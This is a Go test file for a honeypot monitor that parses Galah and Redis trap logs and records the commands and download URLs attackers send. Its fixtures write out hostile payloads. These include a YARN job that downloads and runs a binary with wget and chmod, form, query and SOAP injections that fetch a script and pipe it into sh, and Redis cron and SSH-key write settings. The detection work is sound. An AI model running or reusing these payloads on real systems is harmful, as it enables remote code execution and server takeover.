package main

import (
	"encoding/json"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

func galahPost(ip, path, body string) string {
	var e galahLine
	e.EventTime, e.SrcIP, e.Msg = "2026-12-31 05:40:31.326612483 +0100 CET m=+27560.796501266", ip, "successfulResponse"
	e.Request.Method, e.Request.Request, e.Request.Body = "POST", path, body
	raw, _ := json.Marshal(e)
	return string(raw)
}

func feedOf(b *brain, ip string) string {
	var out []string
	for _, e := range b.S.Feed {
		if e.IP == ip {
			out = append(out, e.Msg)
		}
	}
	return strings.Join(out, "\n")
}

// A job sent to a Hadoop YARN: the command is what matters, not the path.
func TestGalahShowsTheCommand(t *testing.T) {
	b := testBrain(t)
	const u = "http://94.102.61.22/u/u.x86"
	yarn := func(name string) string {
		return `{"application-id":"application_1_0001","application-name":"get-shell","am-container-spec":{"commands":{"command":"cd /tmp; wget http:\/\/94.102.61.22\/u\/u.x86; chmod +x u.x86; ./u.x86 ` + name + `"}},"application-type":"YARN"}`
	}
	b.onGalah(galahPost("8.8.4.4", "/ws/v1/cluster/apps", yarn("yarn1")))
	b.onGalah(galahPost("8.8.4.4", "/ws/v1/cluster/apps", yarn("yarn1")))
	b.onGalah(galahPost("8.8.4.4", "/ws/v1/cluster/apps", yarn("yarn2")))
	p := b.S.Profiles["8.8.4.4"]
	feed := feedOf(b, "8.8.4.4")
	if strings.Count(feed, "sent a command to the LLM honeypot") != 2 || !strings.Contains(feed, "cd /tmp; wget http://94.102.61.22/u/u.x86; chmod +x u.x86") || strings.Contains(feed, "probed") {
		t.Errorf("feed:\n%s", feed)
	}
	k := b.S.URLInfo[u]
	if k == nil || !k.Run || !slices.Equal(k.Traps, []string{"galah"}) || !strings.HasPrefix(k.Cmd, "cd /tmp; wget") {
		t.Fatalf("the lab has %+v", k)
	}
	if !slices.Contains(p.URLs, u) {
		t.Errorf("the dossier has %v", p.URLs)
	}
	if cityDoors[cityDoorOf(feed)] != "Web and AI" {
		t.Error("wrong door in the city")
	}
}

func TestGalahCommandsElsewhere(t *testing.T) {
	const u = "http://94.102.61.22/m.sh"
	for name, line := range map[string]string{
		"form":  galahPost("8.8.4.4", "/apply.cgi", "a=1&ping_addr=%3Bwget+http%3A%2F%2F94.102.61.22%2Fm.sh+-O-%7Csh"),
		"query": galahPost("8.8.4.4", "/shell?cd+/tmp;wget+http://94.102.61.22/m.sh;sh+m.sh", ""),
		"soap":  galahPost("8.8.4.4", "/UD/act?1", `<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body><NewURL>$(/bin/busybox wget http://94.102.61.22/m.sh -O /tmp/m; sh /tmp/m)</NewURL></s:Body></s:Envelope>`),
	} {
		b := testBrain(t)
		b.onGalah(line)
		if len(b.S.URLInfo) != 1 || b.S.URLInfo[u] == nil {
			t.Errorf("%s: the lab has %d addresses, %v", name, len(b.S.URLInfo), b.S.Profiles["8.8.4.4"].URLs)
		}
		if f := feedOf(b, "8.8.4.4"); !strings.Contains(f, "sent a command") || strings.Contains(f, "Envelope") {
			t.Errorf("%s: %s", name, f)
		}
	}
	for name, line := range map[string]string{
		"chat": galahPost("8.8.4.4", "/v1/chat/completions", `{"messages":[{"role":"user","content":"How do I fetch http://files.example.net/a.json with python requests or curl?"}]}`),
		"xml":  galahPost("8.8.4.4", "/xmlrpc.php", `<?xml version="1.0"?><a href="http://files.example.net/x"/>`),
	} {
		b := testBrain(t)
		b.onGalah(line)
		if len(b.S.URLInfo) != 0 || strings.Contains(feedOf(b, "8.8.4.4"), "sent a command") {
			t.Errorf("%s: taken for a command: %v\n%s", name, b.S.URLInfo, feedOf(b, "8.8.4.4"))
		}
	}
}

func TestRedisSettingsSayWhatTheyAre(t *testing.T) {
	for set, want := range map[string]string{
		"dir /var/spool/cron/":            "tried the Redis cron trick",
		"dir /etc/cron.d":                 "tried the Redis cron trick",
		"dbfilename crontab":              "tried the Redis cron trick",
		"dir /root/.ssh":                  "tried the Redis SSH key trick",
		"dbfilename authorized_keys":      "tried the Redis SSH key trick",
		"dbfilename exp.so":               "tried to plant a Redis module",
		"dir /tmp":                        "changed a Redis setting",
		"dbfilename backup.db":            "changed a Redis setting",
		"stop-writes-on-bgsave-error no":  "changed a Redis setting",
		"requirepass /var/spool/cron.txt": "changed a Redis setting",
	} {
		if got := redisSetSays(set); got != want {
			t.Errorf("CONFIG SET %s: %q, want %q", set, got, want)
		}
	}
	b := testBrain(t)
	b.onLure(`{"t":"2026-12-31T10:00:00Z","trap":"redis","ip":"8.8.4.4","action":"config","detail":"dir /tmp"}`)
	if f := feedOf(b, "8.8.4.4"); !strings.Contains(f, "changed a Redis setting: CONFIG SET dir /tmp") {
		t.Error(f)
	}
}

// The addresses missed before are still in the logs: a restart finds them.
func TestOldGalahAddresses(t *testing.T) {
	b := testBrain(t)
	b.cfg.GalahLog = filepath.Join(t.TempDir(), "events.jsonl")
	b.profile("8.8.4.4")
	lines := galahPost("8.8.4.4", "/ws/v1/cluster/apps", `{"command":"wget http://94.102.61.22/u.x86"}`) + "\nnot json\n" +
		galahPost("8.8.4.4", "/v1/chat/completions", `{"content":"what is http://files.example.net/a ?"}`) + "\n"
	if err := os.WriteFile(b.cfg.GalahLog, []byte(lines), 0o600); err != nil {
		t.Fatal(err)
	}
	b.oldURLs()
	k := b.S.URLInfo["http://94.102.61.22/u.x86"]
	if len(b.S.URLInfo) != 1 || k == nil || k.First != "2026-12-31T04:40:31Z" {
		t.Fatalf("got %+v", b.S.URLInfo)
	}
}

// Galah writes the time as Go prints it, clock reading included.
func TestGalahTime(t *testing.T) {
	want := time.Date(2026, 12, 31, 4, 40, 31, 0, time.UTC)
	for _, s := range []string{"2026-12-31 05:40:31.326612483 +0100 CET m=+27560.796501266", "2026-12-31 04:40:31 +0000 UTC", "2026-12-31 06:40:31.3 +0200 +0200 m=+1.5", "2026-12-31T04:40:31Z", "2026-12-31T05:40:31.3+01:00"} {
		if at, err := galahTime(s); err != nil || !at.Truncate(time.Second).Equal(want) {
			t.Errorf("%s: %v %v", s, at, err)
		}
	}
	if _, err := galahTime("t"); err == nil {
		t.Error("no time taken for one")
	}
}
